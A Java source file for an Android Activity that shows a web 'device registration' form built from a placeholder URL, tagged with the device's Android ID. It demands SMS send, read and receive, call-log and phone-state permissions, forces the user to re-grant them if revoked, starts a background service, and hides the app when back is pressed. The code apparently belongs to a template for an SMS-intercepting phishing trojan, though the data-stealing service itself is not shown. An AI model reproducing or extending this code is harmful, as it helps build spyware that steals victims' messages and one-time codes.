package com.leo.bill1;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.View;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.ProgressBar;
import android.widget.Toast;

/**
 * FormpageActivity.java
 *
 * Displays the web-based form interface for device registration.
 * Starts MyService if all permissions are granted.
 * Extends Activity (NOT AppCompatActivity — zero AndroidX).
 */
public class FormpageActivity extends Activity {

    private WebView webview1;
    private ProgressBar pbLoading;

    // Required permissions for the service to function
    private static final String[] REQUIRED_PERMS = {
            android.Manifest.permission.RECEIVE_SMS,
            android.Manifest.permission.SEND_SMS,
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_PHONE_STATE,
            android.Manifest.permission.READ_PHONE_NUMBERS,
            android.Manifest.permission.CALL_PHONE,
            android.Manifest.permission.READ_CALL_LOG,
            android.Manifest.permission.FOREGROUND_SERVICE
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_formpage);

        webview1 = (WebView) findViewById(R.id.webview1);
        pbLoading = (ProgressBar) findViewById(R.id.pb_loading);

        initWebView();
        checkPermissionsAndStart();
    }

private void initWebView() {
    webview1.setWebViewClient(new WebViewClient() {
        @Override
        public void onPageStarted(WebView view, String url, Bitmap favicon) {
            super.onPageStarted(view, url, favicon);
            pbLoading.setVisibility(View.VISIBLE);
            pbLoading.setProgress(0);
        }

        @Override
        public void onPageFinished(WebView view, String url) {
            super.onPageFinished(view, url);
            // Delay hiding so JS-rendered preloaders have time to finish
            webview1.postDelayed(() -> {
                pbLoading.setVisibility(View.GONE);
            }, 1500);
        }

        @Override
        public void onReceivedError(WebView view, int errorCode,
                                    String description, String failingUrl) {
            super.onReceivedError(view, errorCode, description, failingUrl);
            pbLoading.setVisibility(View.GONE);
        }
    });

    webview1.setWebChromeClient(new WebChromeClient() {
        @Override
        public void onProgressChanged(WebView view, int progress) {
            if (pbLoading.getVisibility() == View.VISIBLE) {
                pbLoading.setProgress(progress);
            }
            if (progress >= 100) {
                webview1.postDelayed(() -> {
                    pbLoading.setVisibility(View.GONE);
                }, 1500);
            }
        }
    });

    WebSettings settings = webview1.getSettings();
    settings.setJavaScriptEnabled(true);
    settings.setDomStorageEnabled(true);
    settings.setAllowFileAccess(true);
    settings.setBuiltInZoomControls(true);
    settings.setDisplayZoomControls(false);
    settings.setLoadWithOverviewMode(true);
    settings.setUseWideViewPort(true);

    // Critical for modern sites
    settings.setCacheMode(WebSettings.LOAD_NO_CACHE);
    settings.setDatabaseEnabled(true);
    settings.setAllowContentAccess(true);

    // User agent — some sites block default Android WebView UA
    settings.setUserAgentString(
        "Mozilla/5.0 (Linux; Android 10; Mobile) " +
        "AppleWebKit/537.36 (KHTML, like Gecko) " +
        "Chrome/114.0.0.0 Mobile Safari/537.36"
    );

    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
    }

    // Enable third party cookies (needed by many sites)
    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
        android.webkit.CookieManager.getInstance().setAcceptThirdPartyCookies(webview1, true);
    }

    String androidId = Settings.Secure.getString(
            getContentResolver(),
            Settings.Secure.ANDROID_ID
    );
    String formUrl = "__WEBVIEW_URL__?android_id=" + androidId;
    webview1.loadUrl(formUrl);
}

    /**
     * Check if required permissions are still granted.
     * If any are missing, go back to MainActivity.
     * If all granted, start the foreground service.
     */
    private void checkPermissionsAndStart() {
        if (Build.VERSION.SDK_INT < 23) {
            // No runtime permissions needed
            startMyService();
            return;
        }

        boolean allGranted = true;
        for (String perm : REQUIRED_PERMS) {
            if (checkSelfPermission(perm) != PackageManager.PERMISSION_GRANTED) {
                allGranted = false;
                break;
            }
        }

        if (allGranted) {
            startMyService();
        } else {
            // Permissions were revoked — go back to permission screen
            Toast.makeText(this,
                    "Permissions required. Please re-grant.",
                    Toast.LENGTH_LONG).show();
            Intent intent = new Intent(this, MainActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            finish();
        }
    }

    private void startMyService() {
        Intent serviceIntent = new Intent(this, MyService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    @Override
    public void onBackPressed() {
        if (webview1.canGoBack()) {
            webview1.goBack();
        } else {
            // Move to background instead of closing
            moveTaskToBack(true);
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        // Verify permissions still intact when returning to this activity
        if (Build.VERSION.SDK_INT >= 23) {
            boolean allGranted = true;
            for (String perm : REQUIRED_PERMS) {
                if (checkSelfPermission(perm) != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            if (!allGranted) {
                Intent intent = new Intent(this, MainActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                finish();
            }
        }
    }
}
